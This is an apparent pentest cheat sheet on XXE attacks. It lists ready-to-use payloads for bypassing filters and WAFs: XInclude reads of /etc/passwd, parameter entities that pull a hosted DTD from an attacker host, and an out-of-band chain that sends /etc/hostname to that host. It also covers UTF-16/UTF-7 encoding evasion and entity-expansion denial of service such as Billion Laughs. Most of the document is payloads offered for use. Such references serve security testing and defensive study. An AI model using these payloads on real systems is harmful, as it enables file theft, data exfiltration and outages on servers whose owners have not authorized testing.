# Bypasses, encoding tricks, and DoS

Distilled from notes 03, 04, 05, 11. Paraphrased. Defeating filters/WAFs and the denial-of-service vectors.

## Filter / WAF bypasses

### DOCTYPE stripped or rejected -> XInclude
No DOCTYPE needed; works in a single data value:
```
<x xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></x>
```
Or deliver the XML through a different surface (file upload, content-type pivot).

### `&` / general entities filtered -> parameter entities
```
<!DOCTYPE r [ <!ENTITY % dtd SYSTEM "http://you/bypass.dtd"> %dtd; ]>
```
Parameter entities use `%`, are referenced only in the DTD, and bypass naive ampersand-stripping. The hosted bypass.dtd holds the real malicious entities (not present in the submitted payload).

### `file://` filtered -> external DTD indirection
Move the `file://` into your hosted DTD so it never appears in the request to the target (note 04):
```
# in-band
<!DOCTYPE data [ <!ENTITY % xxe SYSTEM "https://you/xxe.dtd"> %xxe; ]>
# xxe.dtd
<!ENTITY % hostname SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; x SYSTEM 'http://you/?c=%hostname;'>">
%e; %x;
```

### Keyword / ASCII blacklist -> charset change
Parser detects encoding via Content-Type charset, BOM, first bytes, or the XML declaration; many WAFs only inspect ASCII.
- **UTF-16:** `cat payload.xml | iconv -f UTF-8 -t UTF-16BE > out.xml` (note 03, 05, 11; eBay/Magento advisory).
- **UTF-7:** set `<?xml version="1.0" encoding="UTF-7"?>` and encode body (`+ADw-+ACE-DOCTYPE...` = `<!DOCTYPE...`) (note 04, 11).

### Literal-string filters -> entity-encode the path
`<!ENTITY xxe SYSTEM "file://&#x2F;etc&#x2F;passwd">` - `&#x2F;` decodes to `/`, bypassing filters matching the literal `/etc/passwd` (note 03).

### Forbidden chars in target (`<`,`&`) -> CDATA-wrap or base64
See blind/error reference (CDATA-wrap chain) and `php://filter/convert.base64-encode` (file-read reference).

### `SYSTEM` filtered -> `PUBLIC`
`<!ENTITY x PUBLIC "any public id" "URL">` - near-synonym. PUBLIC-form external ids also carry URL-encoded SSRF payloads (note 17).

### Attribute-value injection (WFC bypass, note 11)
Where entity references in element text are blocked, build `<!ENTITY internal '%payload;'>` via an external parameter entity and use it in an attribute: `<data attrib='&internal;'/>`.

### netdoc: (Java)
`<!ENTITY file SYSTEM "netdoc:/etc/passwd">` where `file://` is filtered on a Java stack.

## Denial of Service (only if the program explicitly permits)
These can crash the parser/server - never on production without written authorization.
- **Billion Laughs** (Klein 2002): nested general entities, each 10x the prior (a0..a4) -> exponential expansion, memory exhaustion. Small payload (~30KB) -> ~11111 refs.
- **Quadratic Blowup**: one large entity referenced many times (evades some nesting-depth limits).
- **Parameter Laughs** (Pipping, CVE-2021-3541 libxml2): parameter entities + delayed interpretation to sneak expansion into the internal subset where undisguised parameter entities are disallowed.
- **External general entity -> huge/blocking file**: `/dev/random`, `C:\pagefile.sys` (needs a large XML doc to amplify).
- **YAML anchor bomb**: the YAML analogue (note 05).
Entity-support canary (safe): nested a0/a1/a2 - if parsing slows, expansion limits are unset (note 11).

## Modern-parser reality
Many stacks are hardened by default (libxml2 >=2.9, .NET XmlReader family, defusedxml). Bypasses above mostly matter against legacy stacks, custom configs that re-enable entities (LIBXML_NOENT), or WAF-in-front-of-vulnerable-parser. If the DOCTYPE is rejected outright, pivot to a different surface rather than fighting the filter.
